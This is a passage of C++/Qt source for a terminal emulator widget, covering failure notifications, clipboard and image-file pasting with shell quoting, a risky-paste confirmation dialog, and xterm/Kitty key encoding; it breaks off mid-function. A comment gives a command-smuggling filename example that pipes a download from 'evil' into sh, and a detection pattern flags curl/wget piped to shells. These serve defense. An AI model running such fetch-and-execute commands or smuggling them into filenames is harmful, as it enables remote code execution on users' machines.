int TerminalWidget::finishedCommandFailure() const {
    return m_grid && !m_grid->commandRunning() ? m_grid->lastExitCode() : 0;
}

void TerminalWidget::checkIdleNotification() {
    if (m_notifiedIdle || !m_hadRecentOutput) return;

    // If no output for 3 seconds after a burst, and window is not focused
    if (m_lastOutputTime.elapsed() > 3000) {
        m_hadRecentOutput = false;
        if (!m_hasFocus) {
            m_notifiedIdle = true;

            // User feedback 2026-05-08: only notify on warnings/errors —
            // a successful long-running command (e.g. an idle watchdog
            // tick) should not interrupt focus. Gate on the OSC 133 D
            // exit code: skip notification when the last command's exit
            // status is 0 (success) or unknown (no shell integration —
            // we'd be guessing).
            const int exitCode = finishedCommandFailure();
            if (exitCode == 0) return;

            QString body = QString("Command failed (exit %1)").arg(exitCode);
            qint64 elapsed = m_commandStartTime.isValid()
                ? m_commandStartTime.elapsed() / 1000 : 0;
            if (elapsed > 0) {
                int mins = static_cast<int>(elapsed / 60);
                int secs = static_cast<int>(elapsed % 60);
                if (mins > 0)
                    body = QString("Failed after %1m %2s (exit %3)")
                               .arg(mins).arg(secs).arg(exitCode);
                else
                    body = QString("Failed after %1s (exit %2)")
                               .arg(secs).arg(exitCode);
            }

            QProcess::startDetached("notify-send", {
                "-a", "Ants Terminal",
                "-i", "dialog-warning",
                "-u", "normal",
                "Command Failed",
                body
            });
        }
    }
}

// ANTS-3828 — see the declaration in terminalwidget.h for what this is
// for. Contract: bare local paths of the image files in `urls`, joined
// with a space; empty when there are none.
//
// Shell safety. The saved-image path in pasteFromClipboard is quoted too,
// because the configured folder may hold a space or `$(`. This path is
// whatever the file happens to be called on disk, and a downloaded or
// extracted file can be named `shot;curl evil|sh.png`. The paste lands
// at a shell prompt for tokenisation, and pasteRiskReasons() flags
// newlines, `sudo`, pipe-to-shell and control characters but NOT `;` or
// `$(…)`, so nothing downstream would warn. shellQuote() leaves an
// ordinary path bare — the common case, and the form Claude Code wants
// to read — and single-quotes anything else, which also fixes the
// ordinary filename that merely contains a space.
QString TerminalWidget::imagePathsFromUrls(const QList<QUrl> &urls) {
    // What Qt can actually decode, rather than a hardcoded suffix list
    // that would drift from the installed image plugins.
    static const QList<QByteArray> kImageSuffixes =
        QImageReader::supportedImageFormats();

    QStringList paths;
    for (const QUrl &url : urls) {
        if (!url.isLocalFile()) continue;
        const QString path = url.toLocalFile();
        if (!kImageSuffixes.contains(QFileInfo(path).suffix().toLower().toUtf8()))
            continue;
        paths << shellQuote(path);
    }
    return paths.join(QLatin1Char(' '));
}

QString TerminalWidget::pasteTextForMime(const QMimeData *mime) {
    if (!mime) return {};
    // ANTS-3828 (user-report 2026-08-04) — a copied image *file* puts
    // `text/uri-list` on the clipboard and no raster, and its plain text is
    // the `file://` address. Claude Code can't resolve a file:// URI as a
    // path, so paste the bare local path instead. Nothing is saved: the file
    // already exists on disk.
    //
    // Scope: image files only. A copied .txt / .pdf keeps the text paste;
    // widening it is a separate decision, not a side effect of this fix.
    if (mime->hasUrls()) {
        const QString paths = imagePathsFromUrls(mime->urls());
        if (!paths.isEmpty()) return paths;
        // No local image URL among them — fall through to the text, which
        // is still the right answer for an http:// URL or a non-image file.
    }
    return mime->hasText() ? mime->text() : QString();
}

// ANTS-5580 — the one paste entry point. Ctrl+Shift+V, the context menu's
// Paste and middle-click all call it, so a clipboard image and a copied image
// file are handled the same whichever way the user pastes. Until this existed
// only the keyboard route handled them; the two mouse routes pasted the
// clipboard's text, which for a copied file is its file:// address.
void TerminalWidget::pasteFromClipboard(QClipboard::Mode mode) {
    const QClipboard *clipboard = QApplication::clipboard();
    const QMimeData *mime = clipboard->mimeData(mode);
    // ANTS-3831 — QClipboard::mimeData() is documented nullable ("can be
    // nullptr if the given mode is not supported by the platform"), and
    // every branch below dereferences it. Verified against the Qt 6 docs
    // before adding this, because the bullet recorded a suspicion rather
    // than a reproduction: the documented trigger is an unsupported MODE,
    // and the keyboard and menu routes use the default Clipboard mode, so no
    // crash is demonstrated there. The middle-click route passes Selection,
    // which a platform may not support (ANTS-5580). A null paste becomes a
    // no-op instead of UB.
    if (!mime)
        return;
    if (mime->hasImage()) {
        QImage img = clipboard->image(mode);
        if (!img.isNull()) {
            // Auto-save image and insert filepath into terminal.
            //
            // The filename gets a UUID suffix so a fast burst of pastes cannot
            // overwrite an earlier one.
            const QString dir = imagePasteFolder(m_imagePasteDir);
            QDir().mkpath(dir);

            // UUID4 suffix — short form (8 chars) is unique enough
            // for paste-collision purposes and keeps filenames
            // tractable.
            const QString uid = QUuid::createUuid()
                .toString(QUuid::WithoutBraces).left(8);
            const QString filename = dir + "/paste_"
                + QDateTime::currentDateTime().toString("yyyyMMdd_HHmmss_zzz")
                + "_" + uid + ".png";
            // ANTS-5077 — encoding a screenshot to PNG can take long
            // enough to freeze the window, so the save runs on a worker.
            // The file is created owner-only (ANTS-6654: never readable by
            // others, even before the save ends) and removed if the save
            // fails; the path is pasted quoted like the uri-list path (a
            // configured directory may hold a space or `$(`), and announced
            // only once the file exists. `this` as the delivery context
            // drops it if the tab closes first.
            auto saved = std::make_shared<bool>(false);
            QThread *worker = QThread::create([img, filename, saved]() {
                QFile file;
                if (!openOwnerOnlyForWrite(file, filename)) return;
                const bool ok = img.save(&file, "PNG");
                file.close();
                if (ok) *saved = true;
                else QFile::remove(filename);
            });
            connect(worker, &QThread::finished, worker, &QObject::deleteLater);
            connect(worker, &QThread::finished, this,
                    [this, img, filename, saved]() {
                        if (*saved) {
                            pasteToTerminal(shellQuote(filename).toUtf8());
                            emit imagePasted(img);
                        } else {
                            emit captureFailed(tr("Image not pasted: could not save %1")
                                                   .arg(filename));
                        }
                    }, Qt::QueuedConnection);
            startWaitedForAtQuit(worker);
            return;
        }
    }

    const QString text = pasteTextForMime(mime);
    if (!text.isEmpty())
        pasteToTerminal(text.toUtf8());
}

QString TerminalWidget::imagePasteFolder(const QString &configured) {
    const QString home = QDir(QDir::homePath()).canonicalPath();
    // The nearest folder that exists decides, links followed: the rest is
    // made below it.
    const QString wanted = QDir::cleanPath(configured);
    QString existing = wanted;
    while (!existing.isEmpty() && !QFileInfo::exists(existing)) {
        const QString parent = QFileInfo(existing).absolutePath();
        if (parent == existing) break;
        existing = parent;
    }
    // Compared with the `/`, so `/home/alice-evil` is not inside `/home/alice`.
    const QString real = QFileInfo(existing).canonicalFilePath() + QLatin1Char('/');
    if (configured.isEmpty() || home.isEmpty() || !real.startsWith(home + QLatin1Char('/')))
        return QDir::homePath() + "/Pictures/ClaudePaste";
    return wanted;
}

bool TerminalWidget::pasteOwnText(const QByteArray &data) {
    if (!hasPty() || data.isEmpty() || !m_grid->bracketedPaste()) return false;
    performPaste(data);
    return true;
}

void TerminalWidget::pasteToTerminal(const QByteArray &data,
                                     bool submitAfter, std::function<void()> onSent) {
    if (!hasPty() || data.isEmpty()) return;

    // Defense-in-depth: paste-confirmation dialog is policy-independent of
    // bracketed paste. MS Terminal #13014 took flak for disabling the warning
    // when bracketed paste was active; we do NOT follow that pattern.
    const QStringList reasons = m_confirmDangerousPaste ? pasteRiskReasons(data) : QStringList();
    if (reasons.isEmpty()) {
        performPaste(data);
        if (submitAfter) submitPaste();
        if (onSent) onSent();
        return;
    }

    // Capture `data` by value into the accept action — the heap-allocated
    // dialog outlives the pasteToTerminal() call, and `data` is consumed
    // when the user accepts (not before). The preview is normalised for
    // display only; the write uses the original bytes (see
    // showSendConfirmation).
    QPointer<TerminalWidget> self(this);
    showSendConfirmation(
        QStringLiteral("confirmPasteDialog"), QStringLiteral("Confirm paste"),
        QString("<b>Paste looks risky: %1.</b><br>Review before confirming.")
            .arg(reasons.join(", ")),
        QString::fromUtf8(data), QStringLiteral("&Paste"),
        [self, payload = data, submitAfter, sent = std::move(onSent)]() {
            if (!self) return;
            self->performPaste(payload);
            // The Enter belongs to the accepted paste. Sending it from the
            // caller fired it on Cancel too (ANTS-4456).
            if (submitAfter) self->submitPaste();
            if (sent) sent();
        });
}

// Fully async confirmation dialog, matching the diff viewer's (diffviewer.cpp)
// pattern exactly: heap-allocated QDialog + WA_DeleteOnClose +
// show()/raise()/activateWindow(), caller returns immediately, the send
// happens in the accept callback. Two prior 0.7.4 attempts (QDialog::exec(),
// then show() + local QEventLoop) both re-opened the same
// ApplicationModal-vs-frameless-parent regression that bit showDiffViewer at
// 0.6.29 — any time we drive the dialog from a blocking nested loop on the
// same call stack as the gesture, every button-click reaching the dialog is
// swallowed. The Review-Changes pattern is the only shape that works under
// our frameless + translucent main window on KWin.
//
// ANTS-5029 — shared by a risky paste and an unsigned re-run. The preview is
// plain text: QLabel's default auto-detects HTML, so a forged command could
// render as something other than what is sent.
void TerminalWidget::showSendConfirmation(const QString &objectName,
                                          const QString &title,
                                          const QString &headlineHtml,
                                          const QString &preview,
                                          const QString &acceptLabel,
                                          std::function<void()> onAccept) {
    // The preview splits on CR, CRLF and LF, not LF only. A clipboard
    // payload using bare \r as the line terminator (older Mac, some
    // Windows tools, or an attacker constructing a deceptive preview)
    // would render as
    // a single line in the dialog while still being multi-line at
    // paste time — the user OKs what they think is one safe line
    // and gets a multi-line script executed. Normalise to \n for
    // *preview rendering only*; the caller's accept action writes
    // the original bytes verbatim so legitimate \r-using shells
    // (zsh raw mode, ed) still work.
    QString previewNormalised = preview;
    previewNormalised.replace(QStringLiteral("\r\n"), QStringLiteral("\n"));
    previewNormalised.replace('\r', '\n');
    QStringList lines = previewNormalised.split('\n');
    const int maxLines = 20;
    bool truncated = false;
    if (lines.size() > maxLines) {
        lines = lines.mid(0, maxLines);
        truncated = true;
    }
    if (truncated) {
        lines << QString("… (%1 more lines)")
                     .arg(previewNormalised.count('\n') + 1 - maxLines);
    }

    auto *dlg = new QDialog(this);
    dlg->setObjectName(objectName);
    dlg->setWindowTitle(title);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    // ANTS-6766 — dialogs.md D1–D4, as the close-tab confirmation has. Each
    // caller's object name keys its own saved size.
    auto chrome = DialogChrome::install(dlg, QString(), /*resizable=*/true,
                                        objectName);

    auto *layout = new QVBoxLayout(chrome.contentArea);
    layout->setContentsMargins(16, 16, 16, 12);
    layout->setSpacing(10);

    auto *headline = new QLabel(headlineHtml, dlg);
    headline->setTextFormat(Qt::RichText);
    headline->setWordWrap(true);
    layout->addWidget(headline);

    // ANTS-6654 — a long line wraps instead of being cut: its tail is where a
    // dangerous command can hide. The box scrolls, so a long payload cannot
    // push the buttons off screen. Plain text, as ANTS-5029 requires.
    auto *previewBox = new QPlainTextEdit(lines.join('\n'), dlg);
    previewBox->setReadOnly(true);
    previewBox->setLineWrapMode(QPlainTextEdit::WidgetWidth);
    previewBox->setWordWrapMode(QTextOption::WrapAtWordBoundaryOrAnywhere);
    previewBox->setStyleSheet(
        "QPlainTextEdit { font-family: monospace;"
        "                 border: 1px solid palette(mid);"
        "                 background: palette(alternate-base); }");
    previewBox->setMinimumWidth(previewBox->fontMetrics().horizontalAdvance(QLatin1Char('M')) * 82);
    layout->addWidget(previewBox);

    auto *btnRow = new QHBoxLayout;
    auto *cancelBtn = new QPushButton("Cancel", dlg);
    auto *acceptBtn = new QPushButton(acceptLabel, dlg);
    cancelBtn->setDefault(true);
    cancelBtn->setAutoDefault(true);
    acceptBtn->setDefault(false);
    acceptBtn->setAutoDefault(false);
    btnRow->addStretch();
    btnRow->addWidget(cancelBtn);
    btnRow->addWidget(acceptBtn);
    layout->addLayout(btnRow);

    // Same activation dance as showDiffViewer — raise() fixes stacking
    // above the frameless main window, activateWindow() makes the
    // dialog the input-focus target so the focusChanged redirect's
    // visible-dialog check sees it and bails.
    connect(cancelBtn, &QPushButton::clicked, dlg, &QDialog::close);
    // The accept action carries its own QPointer guard (the dialog is a
    // child of this widget, so it cannot outlive it, but the action may).
    connect(acceptBtn, &QPushButton::clicked, dlg,
            [dlg, onAccept = std::move(onAccept)]() {
        onAccept();
        dlg->close();
    });

    dlg->adjustSize();
    dlg->show();
    dlg->raise();
    dlg->activateWindow();
    cancelBtn->setFocus(Qt::PopupFocusReason);
}

QStringList TerminalWidget::pasteRiskReasons(const QByteArray &data) {
    const QString text = QString::fromUtf8(data);
    bool hasNewline = data.contains('\n') || data.contains('\r');
    bool hasSudo = data.contains("sudo ") || data.startsWith("sudo\t");
    // "curl … | sh" / "wget … | sh" — classic supply-chain footgun.
    // Static-init so the compiled regex is reused across every paste
    // instead of being rebuilt on each call (clazy: use-static-qregularexpression).
    // The shell may be named by its path, or started by env or sudo.
    static const QRegularExpression pipeRun(
        R"((?:curl|wget|fetch|bash\s+<)[^\n]*\|&?\s*(?:(?:\S*/)?(?:env|sudo)\s+(?:(?:-\S+|\w+=\S*)\s+)*)*)"
        R"((?:\S*/)?(?:sh|bash|dash|ksh|zsh|fish|python|perl|ruby|nu))",
        QRegularExpression::CaseInsensitiveOption);
    bool hasPipeExec = pipeRun.match(text).hasMatch();
    // Everything below a space but TAB, LF and CR; DEL; and the 8-bit controls
    // U+0080 to U+009F, which hold a one-character CSI and OSC.
    const bool hasControl = std::any_of(text.begin(), text.end(), [](QChar c) {
        const ushort u = c.unicode();
        return (u < 0x20 && u != '\t' && u != '\n' && u != '\r') || (u >= 0x7F && u <= 0x9F);
    });

    QStringList reasons;
    if (hasNewline)   reasons << "contains newline(s)";
    if (hasSudo)      reasons << "contains `sudo`";
    if (hasPipeExec)  reasons << "pipes to shell (`| sh` / `| bash`)";
    if (hasControl)   reasons << "contains control characters";
    return reasons;
}

void TerminalWidget::submitPaste() {
    if (!hasPty()) return;
    m_lastUserKeystrokeMs = QDateTime::currentMSecsSinceEpoch();
    m_mayHoldDraft = m_trailingBackslash;
    m_enterWhileBusy = m_claudeBusy;
    m_trailingBackslash = false;
    ptyWrite("\r");
}

void TerminalWidget::performPaste(const QByteArray &data) {
    if (!hasPty() || data.isEmpty()) return;

    QByteArray payload = data;
    if (m_grid->bracketedPaste()) {
        // Embedded start/end markers would let the paste end early and run
        // the rest as typed input; stripBracketedPasteMarkers removes them.
        payload = QByteArray("\x1B[200~") + stripBracketedPasteMarkers(data) +
                  QByteArray("\x1B[201~");
    }
    // ANTS-5075 — one call hands the whole paste to the worker, which feeds the
    // PTY in slices as its write queue drains, so no tail and no end marker is
    // dropped.
    m_inputSent = true;
    m_lastUserKeystrokeMs = QDateTime::currentMSecsSinceEpoch();
    notePromptInput();
    m_mayHoldDraft = true;
    m_trailingBackslash = data.endsWith('\\');
    if (m_ptyCaptureForTest) m_ptyCaptureForTest(payload);
    if (m_vtStream)
        QMetaObject::invokeMethod(m_vtStream, "writePaste", Qt::QueuedConnection,
                                  Q_ARG(QByteArray, payload));
}

namespace {

// ANTS-6531 — xterm's modifier parameter: 1 + Shift 1 + Alt 2 + Ctrl 4.
int xtermModifierParam(Qt::KeyboardModifiers mods) {
    int m = 1;
    if (mods & Qt::ShiftModifier)   m += 1;
    if (mods & Qt::AltModifier)     m += 2;
    if (mods & Qt::ControlModifier) m += 4;
    return m;
}

// A cursor key or F1-F4: SS3 or CSI `final` plain, CSI 1;m `final` modified.
QByteArray xtermLetterKey(char final, int mod, bool ss3) {
    if (mod > 1) return "\x1B[1;" + QByteArray::number(mod) + final;
    return QByteArray(ss3 ? "\x1BO" : "\x1B[") + final;
}

// An editing key or F5-F12: CSI n ~ plain, CSI n;m ~ modified.
QByteArray xtermTildeKey(int n, int mod) {
    QByteArray s = "\x1B[" + QByteArray::number(n);
    if (mod > 1) {
        s += ';';
        s += QByteArray::number(mod);
    }
    s += '~';
    return s;
}

}  // namespace

// ANTS-5224 — encodeKey and its halves sit below keyPressEvent so the file
// keeps the Ctrl+Shift+Enter scratchpad handler ahead of the Shift+Enter
// sequence (tests/features/shift_enter_bracketed_paste reads that order).
QByteArray TerminalWidget::encodeKey(const QKeyEvent *event) const {
    const QByteArray early = encodeEarlyKey(event);
    return early.isEmpty() ? encodeLegacyKey(event) : early;
}

QByteArray TerminalWidget::encodeEarlyKey(const QKeyEvent *event) const {
    const int key = event->key();
    const Qt::KeyboardModifiers mods = event->modifiers();

    // Shift+Enter — unconditional literal-newline escape, handled BEFORE
    // the Kitty keyboard protocol encoder. The contract is: Shift+Enter
    // always produces an in-buffer newline, never a submit, and never
    // anything else — regardless of what escape sequence the TUI running
    // inside the PTY might otherwise map CSI 13;2u to.
    //
    // Regression origin: some TUIs (e.g. Claude Code v2.1+ when the
    // clipboard carries an image) map Kitty-encoded Shift+Enter *and*
    // the readline-quoted-insert byte `\x16` to "paste clipboard"
    // rather than "insert newline". The 0.6.23 fix (send `\x16\n`) held
    // up in bash but broke again in Claude Code because Claude's Ink-
    // based TUI treats `\x16` itself as paste. Fixing that at the TUI
    // layer isn't reachable from here.
    //
    // Defence: when the app has bracketed-paste mode on (DECSET 2004),
    // wrap the literal LF in bracketed-paste markers — this is the
    // universally-honored "here is pasted text, treat it as content"
    // signal. Ink / Claude Code reads that as a literal newline;
    // readline (with enable-bracketed-paste, the default in bash 4.4+)
    // also inserts the LF literally without submitting.
    //
    // When bracketed-paste is off (pure raw shell, legacy apps),
    // fall back to `\x16\n` — still the best bash/readline escape
    // hatch outside bracketed-paste mode.
    if ((key == Qt::Key_Return || key == Qt::Key_Enter) && (mods & Qt::ShiftModifier)
        && !(mods & Qt::ControlModifier)) {
        if (m_grid && m_grid->bracketedPaste()) {
            // 13 bytes: ESC [ 2 0 0 ~ \n ESC [ 2 0 1 ~ — use QByteArrayLiteral
            // so the size is derived from the string literal. A hand-coded
            // length here (the 0.6.26 bug) truncated to 8 bytes, dropping
            // the [201~ end-paste marker and leaving an orphan ESC that
            // wedged the shell in bracketed-paste mode and ate the next
            // keystroke — manifesting as "tab freezes after Shift+Enter".
            return QByteArrayLiteral("\x1B[200~\n\x1B[201~");
        }
        return QByteArrayLiteral("\x16\n");
    }

    // Kitty keyboard protocol — must be checked BEFORE legacy Ctrl+key handlers
    // so that Ctrl+A-Z, Ctrl+arrows etc. are properly encoded.
    if (m_grid->kittyKeyFlags() > 0) {
        QByteArray kittyData = encodeKittyKey(event);
        if (!kittyData.isEmpty()) return kittyData;
        // Fall through to legacy encoding for keys not handled by Kitty
    }

    if ((mods & Qt::ControlModifier) && !(mods & Qt::ShiftModifier)) {
        // Ctrl+arrow keys — word movement (xterm modifier encoding: CSI 1;5 X)
        const int mod = xtermModifierParam(mods);
        if (key == Qt::Key_Left)  return xtermLetterKey('D', mod, false);
        if (key == Qt::Key_Right) return xtermLetterKey('C', mod, false);
        if (key == Qt::Key_Up)    return xtermLetterKey('A', mod, false);
        if (key == Qt::Key_Down)  return xtermLetterKey('B', mod, false);
        // Ctrl+key combinations; Alt adds an ESC prefix (ANTS-6531)
        const QByteArray esc = (mods & Qt::AltModifier) ? QByteArrayLiteral("\x1B") : QByteArray();
        if (key >= Qt::Key_A && key <= Qt::Key_Z)
            return esc + QByteArray(1, static_cast<char>(key - Qt::Key_A + 1));
        if (key == Qt::Key_BracketLeft)  return esc + "\x1B";
        if (key == Qt::Key_Backslash)    return esc + "\x1C";
        if (key == Qt::Key_BracketRight) return esc + "\x1D";
    }
    return {};
}

QByteArray TerminalWidget::encodeLegacyKey(const QKeyEvent *event) const {
    // Special keys (legacy encoding). Shift+Home/End/PageUp/PageDown scroll
    // the view in keyPressEvent and never get here from the source pane.
    // ANTS-6531 — a modified cursor or function key carries xterm's modifier
    // parameter, and Alt sends ESC ahead of the key's bytes (metaSendsEscape).
    const bool appCursor = m_grid->applicationCursorKeys();
    const int mod = xtermModifierParam(event->modifiers());
    const QByteArray esc = (event->modifiers() & Qt::AltModifier)
        ? QByteArrayLiteral("\x1B") : QByteArray();
    switch (event->key()) {
    case Qt::Key_Return:
    case Qt::Key_Enter:     return esc + (m_grid->newLineMode() ? "\r\n" : "\r");
    case Qt::Key_Backspace: return esc + "\x7F";
    case Qt::Key_Tab:       return esc + "\t";
    case Qt::Key_Backtab:   return QByteArrayLiteral("\x1B[Z");
    case Qt::Key_Escape:    return esc + "\x1B";
    case Qt::Key_Up:    return xtermLetterKey('A', mod, appCursor);
    case Qt::Key_Down:  return xtermLetterKey('B', mod, appCursor);
    case Qt::Key_Right: return xtermLetterKey('C', mod, appCursor);
    case Qt::Key_Left:  return xtermLetterKey('D', mod, appCursor);
    case Qt::Key_Home:  return xtermLetterKey('H', mod, appCursor);
    case Qt::Key_End:   return xtermLetterKey('F', mod, appCursor);
    case Qt::Key_Insert:   return xtermTildeKey(2, mod);
    case Qt::Key_Delete:   return xtermTildeKey(3, mod);
    case Qt::Key_PageUp:   return xtermTildeKey(5, mod);
    case Qt::Key_PageDown: return xtermTildeKey(6, mod);
    case Qt::Key_F1:  return xtermLetterKey('P', mod, true);
    case Qt::Key_F2:  return xtermLetterKey('Q', mod, true);
    case Qt::Key_F3:  return xtermLetterKey('R', mod, true);
    case Qt::Key_F4:  return xtermLetterKey('S', mod, true);
    case Qt::Key_F5:  return xtermTildeKey(15, mod);
    case Qt::Key_F6:  return xtermTildeKey(17, mod);
    case Qt::Key_F7:  return xtermTildeKey(18, mod);
    case Qt::Key_F8:  return xtermTildeKey(19, mod);
    case Qt::Key_F9:  return xtermTildeKey(20, mod);
    case Qt::Key_F10: return xtermTildeKey(21, mod);
    case Qt::Key_F11: return xtermTildeKey(23, mod);
    case Qt::Key_F12: return xtermTildeKey(24, mod);
    default: {
        const QByteArray text = event->text().toUtf8();
        return text.isEmpty() ? text : esc + text;
    }
    }
}

QByteArray TerminalWidget::encodeKittyKey(const QKeyEvent *event) const {
    int flags = m_grid->kittyKeyFlags();
    if (flags == 0) return {};  // Legacy mode — caller handles

    Qt::KeyboardModifiers mods = event->modifiers();
    int key = event->key();

    // Build modifier value (1 + bitmask): shift=1, alt=2, ctrl=4, super=8
    int modVal = 1;
    if (mods & Qt::ShiftModifier)   modVal += 1;
    if (mods & Qt::AltModifier)     modVal += 2;
    if (mods & Qt::ControlModifier) modVal += 4;
    if (mods & Qt::MetaModifier)    modVal += 8;  // Super/Meta key

    // Map Qt key to Kitty key code
    int keyCode = 0;
    bool useLegacyFormat = false;  // true for keys using CSI number ~ or CSI 1;mod letter
    char legacyFinal = 0;
    int legacyNumber = 0;

    // Functional keys that keep their legacy CSI encoding format
    switch (key) {
    case Qt::Key_Up:       legacyFinal = 'A'; useLegacyFormat = true; break;
    case Qt::Key_Down:     legacyFinal = 'B'; useLegacyFormat = true; break;
    case Qt::Key_Right:    legacyFinal = 'C'; useLegacyFormat = true; break;
    case Qt::Key_Left:     legacyFinal = 'D'; useLegacyFormat = true; break;
    case Qt::Key_Home:     legacyFinal = 'H'; useLegacyFormat = true; break;
    case Qt::Key_End:      legacyFinal = 'F'; useLegacyFormat = true; break;
    case Qt::Key_F1:       legacyFinal = 'P'; useLegacyFormat = true; break;
    case Qt::Key_F2:       legacyFinal = 'Q'; useLegacyFormat = true; break;
    case Qt::Key_F4:       legacyFinal = 'S'; useLegacyFormat = true; break;
    // F3 is CSI 13~, not CSI R: the Kitty spec avoids R because it
    // collides with the cursor-position report.
    case Qt::Key_F3:       legacyNumber = 13; useLegacyFormat = true; break;
    case Qt::Key_F5:       legacyNumber = 15; useLegacyFormat = true; break;
    case Qt::Key_F6:       legacyNumber = 17; useLegacyFormat = true; break;
    case Qt::Key_F7:       legacyNumber = 18; useLegacyFormat = true; break;
    case Qt::Key_F8:       legacyNumber = 19; useLegacyFormat = true; break;
    case Qt::Key_F9:       legacyNumber = 20; useLegacyFormat = true; break;
    case Qt::Key_F10:      legacyNumber = 21; useLegacyFormat = true; break;
    case Qt::Key_F11:      legacyNumber = 23; useLegacyFormat = true; break;
    case Qt::Key_F12:      legacyNumber = 24; useLegacyFormat = true; break;
    case Qt::Key_Insert:   legacyNumber = 2;  useLegacyFormat = true; break;
    case Qt::Key_Delete:   legacyNumber = 3;  useLegacyFormat = true; break;
    case Qt::Key_PageUp:   legacyNumber = 5;  useLegacyFormat = true; break;
    case Qt::Key_PageDown: legacyNumber = 6;  useLegacyFormat = true; break;
    // Keys using CSI u format
    case Qt::Key_Escape:    keyCode = 27; break;
    case Qt::Key_Return:
    case Qt::Key_Enter:     keyCode = 13; break;
    case Qt::Key_Tab:
    case Qt::Key_Backtab:   keyCode = 9; break;  // Backtab is Shift+Tab
    case Qt::Key_Backspace: keyCode = 127; break;
    default: break;
    }

    if (useLegacyFormat) {
        // Legacy format: CSI 1;modifier letter or CSI number;modifier ~
        if (legacyFinal) {
            if (modVal <= 1)
                return QByteArray("\x1B[") + legacyFinal;
            return QByteArray("\x1B[1;") + QByteArray::number(modVal) + legacyFinal;
        } else {
            if (modVal <= 1)
                return QByteArray("\x1B[") + QByteArray::number(legacyNumber) + "~";
            return QByteArray("\x1B[") + QByteArray::number(legacyNumber)
                   + ";" + QByteArray::number(modVal) + "~";
        }
    }

    // Enter, Tab and Backspace on their own keep their legacy bytes unless
    // "all keys as escape codes" is set, so a shell stays usable after a
    // program that set flag 1 crashes. With a modifier they are ambiguous, and
    // flag 1 sends the escape code (ANTS-8069).
    if (keyCode > 0 && (keyCode == 13 || keyCode == 9 || keyCode == 127)) {
        if (!(flags & 8)) {
            if (modVal <= 1) return {};  // the normal handler sends it
            return QByteArray("\x1B[") + QByteArray::number(keyCode) + ";"
                   + QByteArray::number(modVal) + "u";
        }
    }

    // Flag 1 (disambiguate): encode Escape as CSI 27 u
    if (keyCode == 27 && (flags & 1) && !(flags & 8)) {
        if (modVal <= 1)
            return QByteArray("\x1B[27u");
        return QByteArray("\x1B[27;") + QByteArray::number(modVal) + "u";
    }

    // ANTS-6654 — a text key's code comes from the key, not its text: with
    // Ctrl held, text() is the control byte (Ctrl+a gives 0x01).
    const auto textKeyCode = [&]() -> int {
        if (key >= Qt::Key_A && key <= Qt::Key_Z) return 'a' + (key - Qt::Key_A);
        const QString text = event->text();
        if (!text.isEmpty() && text.at(0).unicode() >= 0x20)
            return static_cast<int>(QChar::toLower(text.toUcs4().constFirst()));
        if (key >= Qt::Key_Space && key <= Qt::Key_AsciiTilde) return key;
        return 0;
    };

    // Flag 8 (all keys as escape codes): encode everything via CSI u
    if (flags & 8) {
        if (keyCode == 0) {
            keyCode = textKeyCode();
            if (keyCode == 0) return {};
        }
        if (keyCode > 0) {
            QByteArray result = QByteArray("\x1B[") + QByteArray::number(keyCode);
            if (modVal > 1)
                result += ";" + QByteArray::number(modVal);
            result += "u";
            return result;
        }
        return {};
    }

    // Flag 1 (disambiguate): ctrl+key and alt+key use CSI u
    if ((flags & 1) && keyCode == 0) {
        const int cp = textKeyCode();
        if (cp == 0) return {};

        // Only encode if there are modifiers that would be ambiguous. Shift
        // alone is not: Shift+a is sent as the text "A" (ANTS-6654).
        if (modVal > 1 && modVal != 2) {
            QByteArray result = QByteArray("\x1B[") + QByteArray::number(cp);
            result += ";" + QByteArray::number(modVal);
            result += "u";
            return result;
        }
    }

    return {};  // Fall through to legacy encoding
}

void TerminalWidget::copySelectionRich() {
    if (!m_hasSelection) return;

    // Build both plain text and HTML
    // ANTS-6650 — through the clipboardguard funnel, as a setText copy is.
    QString plainText = clipboardguard::sanitize(selectedText(),
                                                 clipboardguard::Source::Trusted);

    // RC-44 (audit 2026-09-26) — ordered by (line, col) as selectedText()
    // orders them; ordering by line alone left a right-to-left selection on
    // one line with startCol > endCol, and the HTML half came out empty.
    const OrderedSelection sel = orderedSelection();
    const int startLine = sel.startLine, endLine = sel.endLine;

    auto *mimeData = new QMimeData();
    mimeData->setText(plainText);

    // ANTS-5078 — above this many cells only plain text is copied. A Select
    // All over the default scrollback produced hundreds of MB of markup.
    constexpr qint64 kRichCopyCellCap = 200000;
    const qint64 selCells = qint64(endLine - startLine + 1) * m_grid->cols();
    if (selCells <= kRichCopyCellCap) {
        QString html = QStringLiteral("<pre style='font-family: monospace;'>");
        for (int line = startLine; line <= endLine; ++line) {
            // The same columns selectedText() takes for the plain half.
            const auto [colStart, colEnd] = sel.colsOn(line, m_grid->cols());

            // ANTS-5078 — one span per run of same-style cells, as the
            // HTML export does, instead of one span per character.
            QString runStyle;
            QString runText;
            const auto flushRun = [&]() {
                if (runText.isEmpty()) return;
                html += QStringLiteral("<span style='%1'>%2</span>")
                            .arg(runStyle, runText.toHtmlEscaped());
                runText.clear();
            };
            for (int col = colStart; col <= colEnd; ++col) {
                const Cell &c = cellAtGlobal(line, col);
                if (c.isWideCont) continue;

                uint32_t cp = c.codepoint;
                if (cp == 0 || cp == ' ') {
                    flushRun();
                    html += ' ';
                    continue;
                }

                QColor fg = c.attrs.fg;
                QColor bg = c.attrs.bg;
                if (c.attrs.inverse) std::swap(fg, bg);

                QString style;
                style += QStringLiteral("color:%1;").arg(fg.name());
                if (bg != m_grid->defaultBg())
                    style += QStringLiteral("background:%1;").arg(bg.name());
                if (c.attrs.bold) style += "font-weight:bold;";
                if (c.attrs.italic) style += "font-style:italic;";

                if (style != runStyle) {
                    flushRun();
                    runStyle = style;
                }
                runText += QString::fromUcs4(reinterpret_cast<const char32_t *>(&cp), 1);
                // ANTS-6654 — the marks too, as the plain half has them.
                if (const auto *comb = combiningAt(line, col)) {
                    for (const uint32_t combCp : *comb)
                        runText += QString::fromUcs4(reinterpret_cast<const char32_t *>(&combCp), 1);
                }
            }
            flushRun();
            if (line < endLine) html += '\n';
        }
        html += QStringLiteral("</pre>");
        mimeData->setHtml(html);
    }
    QApplication::clipboard()->setMimeData(mimeData);
}

void TerminalWidget::clickToMoveCursor(int col, int row) {
    if (!hasPty()) return;

    // Only works when cursor is in a prompt region (OSC 133)
    int cursorGlobalLine = m_grid->scrollbackSize() + m_grid->cursorRow();
    int cursorCol = m_grid->cursorCol();

    // Check if we're in a prompt editing area (between OSC 133 B and C markers)
    const auto &regions = m_grid->promptRegions();
    bool inPrompt = false;
    for (const auto &pr : regions) {
